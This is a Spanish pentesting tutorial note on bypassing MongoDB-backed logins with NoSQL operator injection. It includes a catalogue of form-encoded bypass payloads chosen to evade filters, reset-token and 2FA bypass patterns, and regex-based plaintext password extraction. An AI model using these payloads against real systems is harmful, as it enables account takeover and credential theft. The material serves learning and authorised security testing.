---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Inyectar operadores para que la consulta de credenciales case sin conocerlas, y por qué contra un login moderno con bcrypt el ataque cambia de objetivo"
Fecha de actualización: 2026-12-17
Nota previa: "[[02 - Detección de NoSQL injection]]"
Nota siguiente: "[[04 - Extracción de datos in-band]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

El uso más directo de la NoSQLi es el **bypass de autenticación**: inyectar operadores para que la consulta de credenciales devuelva un usuario **sin conocer email ni contraseña**. Es el análogo del [[02 - Bypass de autenticación con LDAP|bypass en LDAP]], adaptado a la inyección de operadores.

Funciona con una condición que el material formativo nunca explicita, y que decide si pierdes cinco minutos o dos horas: **ambas credenciales tienen que viajar en la misma consulta**.

# Los dos diseños de login y qué permite cada uno

```javascript
// Diseño A — credenciales en una sola consulta (legacy, o password pre-hasheada en cliente)
db.users.findOne({ email: req.body.email, password: req.body.password });

// Diseño B — dos pasos: buscar usuario, luego verificar hash en el código (moderno)
const user = await User.findOne({ email: req.body.email });
if (user && await bcrypt.compare(req.body.password, user.password)) { /* login */ }
```

| | Diseño A | Diseño B |
| - | - | - |
| Inyectar en `password` | ✅ Casa cualquier cosa → **sesión** | ❌ El operador se compara como texto contra el hash → siempre falla |
| Inyectar en `email` | ✅ | ✅ Devuelve **el usuario que tú elijas**, pero sin sesión |
| Resultado | Bypass completo | Oráculo de enumeración y extracción |

<mark style="background: #FF5582A6;">Contra el diseño B, el bypass "de libro" **no funciona**</mark> y mucha gente concluye que no hay inyección. La hay: lo que cambia es el objetivo. En vez de pedir sesión, usas el control sobre `email` para construir un oráculo (¿existe un usuario cuyo email empiece por `a`?) y, sobre todo, buscas el mismo bug en los flujos **hermanos**, donde sí se compara un secreto contra la base:

```javascript
// El verdadero premio en una app moderna: el flujo de reset
db.users.findOne({ resetToken: req.query.token });      // ← {"$ne": null} devuelve el primer token activo
db.users.findOne({ _id: id, twoFactorCode: req.body.code });  // ← {"$ne": null} salta el 2FA
db.sessions.findOne({ token: req.cookies.sid });        // ← {"$gt": ""} devuelve una sesión ajena
```

<mark style="background: #FFB86CA6;">Un `{"$ne": null}` en el parámetro `token` de un reset de contraseña es account takeover completo</mark> y no depende de cómo se guarde el hash: el token sí se compara contra la base de datos. Ese es el patrón que paga en bug bounty hoy, no el `admin' || 1==1` del login.

# El login vulnerable (diseño A)

Un portal construye la consulta con email y contraseña sin sanitizar:

```javascript
db.mangomail.users.find({ email: <email>, password: <password> })
```

Ambos son entrada del usuario → controlamos los dos operandos.

## Bypass con `$ne`

Pedir un documento donde el email **no sea** un valor inválido conocido y la contraseña **tampoco**. Como los usuarios reales no tienen esos valores, el filtro casa con el primer documento de la colección:

```javascript
db.users.find({ email: {$ne: "test@test.com"}, password: {$ne: "test"} })
```

> [!important]+ La notación de corchetes: operadores en parámetros URL-encoded
> El *gotcha* práctico: si el endpoint no acepta JSON sino `application/x-www-form-urlencoded`, no puedes mandar `{"$ne": ...}` directamente. <mark style="background: #8000E1A6;">La sintaxis `param[$op]=val` hace que PHP y Express-con-`extended: true` parseen el parámetro como un objeto</mark> — `email[$ne]=test@test.com` se convierte en `['email' => ['$ne' => 'test@test.com']]`:
> ```http
> POST /index.php HTTP/1.1
> Content-Type: application/x-www-form-urlencoded
>
> email[$ne]=test@test.com&password[$ne]=test
> ```
> Sin esta notación solo puedes enviar strings; con ella, operadores. Qué stack la admite y cuál no está en la [[01 - Introducción a la NoSQL injection#Qué framework te regala el objeto: el dato que casi nadie explica|tabla de frameworks]].

## El catálogo de operadores para el bypass

Conviene llevar varios en la recámara: los WAF y los sanitizadores suelen bloquear los dos o tres más conocidos y dejar el resto pasar.

```text
# Comodines por comparación — cualquier string es "mayor" que la cadena vacía
email[$gt]=&password[$gt]=
email[$gte]=&password[$gte]=
email[$lt]=~&password[$lt]=~          # ~ (0x7E) es el imprimible ASCII más alto

# Comodín por expresión regular
email[$regex]=.*&password[$regex]=.*
email[$regex]=^.*$&password[$regex]=^.*$

# Negación de un valor imposible
email[$nin][]=nope&password[$nin][]=nope
email[$not][$eq]=nope&password[$not][$eq]=nope

# Por tipo BSON: "cualquier documento cuyo campo sea un string" (BSON type 2)
email[$type]=2&password[$type]=2

# Usuario concreto conocido, contraseña comodín
email=admin@mangomail.com&password[$ne]=x
email=admin@mangomail.com&password[$regex]=.*
```

<mark style="background: #FFB86CA6;">Todos logran lo mismo: que el filtro case al menos un documento</mark> sin credenciales válidas. La diferencia está en cuál sobrevive al filtro de la aplicación — `$type` y `$not` son los que menos aparecen en las blacklists.

## Elegir a quién suplantar

El `$ne`/`$gt` te da "el primer documento que casa", que suele ser el más antiguo — y en muchas aplicaciones el administrador se creó primero, así que coincide. Pero no es fiable. Para dirigir el ataque:

```text
# Si conoces el email del admin
email=admin@target.com&password[$gt]=

# Si conoces un prefijo (dominio corporativo)
email[$regex]=^admin&password[$gt]=

# Lista de candidatos de una tacada
email[$in][]=admin@t.com&email[$in][]=root@t.com&password[$gt]=

# Excluir tu propia cuenta para ver si hay más de un usuario
email[$nin][]=mi@cuenta.com&password[$gt]=
```

> [!success]+ El test de 30 segundos
> En cualquier login de un programa de bug bounty, antes de nada: manda `email[$ne]=x&password[$ne]=x`, luego lo mismo como JSON con `{"$gt":""}`. Si el formulario pasa de "credenciales inválidas" a sesión iniciada, o si el tamaño de la respuesta cambia, tienes NoSQLi. <mark style="background: #FF5582A6;">Si la respuesta es un `500` con `MongoError`, también</mark>: no has autenticado, pero has confirmado el motor y que tu objeto llega al driver.

# Cuando la contraseña se guarda en claro: extraerla, no saltarla

Si el diseño A se da porque la contraseña está en texto plano (o en MD5 sin salt), el `$regex` convierte el login en un oráculo de extracción. En vez de saltarte la autenticación, **recuperas la credencial**, que vale mucho más (reutilización en otros servicios, persistencia):

```text
email=admin@mangomail.com&password[$regex]=^a      → "credenciales inválidas"
email=admin@mangomail.com&password[$regex]=^P      → sesión iniciada  ⇒ empieza por P
email=admin@mangomail.com&password[$regex]=^P4     → sesión iniciada  ⇒ sigue por 4
```

Cada acierto extiende el prefijo. La mecánica completa y su automatización, en [[05 - Extracción de datos ciega y automatización]]. Si la contraseña está hasheada con bcrypt, esto solo te confirma que el campo existe: el `$regex` casaría contra el hash, no contra la contraseña.

# Qué hacer cuando el casting bloquea el operador

Si la aplicación castea (`strval()`, un schema de Mongoose con `email: String`), la inyección de operadores muere en ese campo. Las vías que quedan, por orden:

1. **Otro campo del mismo endpoint** — es habitual castear `email` y olvidar `rememberMe`, `redirect` o `deviceId`.
2. **Otro endpoint del mismo flujo** — reset, verificación de email, 2FA, invitación.
3. **`$where` concatenado** — el casting no lo protege, porque ahí no se inyecta un objeto sino texto ([[07 - Server-Side JavaScript Injection|SSJI]]).
4. **El `populate()` de Mongoose** — el casting del schema no cubre la opción `match`, y ahí vive [[08 - NoSQLi en Mongoose y el stack Node|CVE-2025-23061]].
5. **Prototype pollution** — en Node, contaminar `Object.prototype` con una clave `$ne` hace que el filtro la herede aunque el input se hubiese limpiado. Enlaza con [[00 - Introducción a Prototype Pollution|Prototype Pollution]].

Con acceso conseguido, el siguiente objetivo es sacar datos de la base: [[04 - Extracción de datos in-band]].

> [!info]+ Fuentes
> - [PortSwigger — NoSQL operator injection (login bypass)](https://portswigger.net/web-security/nosql-injection#nosql-operator-injection)
> - [MongoDB — `$type` y códigos de tipo BSON](https://www.mongodb.com/docs/manual/reference/operator/query/type/) · [orden de comparación BSON](https://www.mongodb.com/docs/manual/reference/bson-type-comparison-order/)
> - [PayloadsAllTheThings — NoSQL Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/NoSQL%20Injection/)
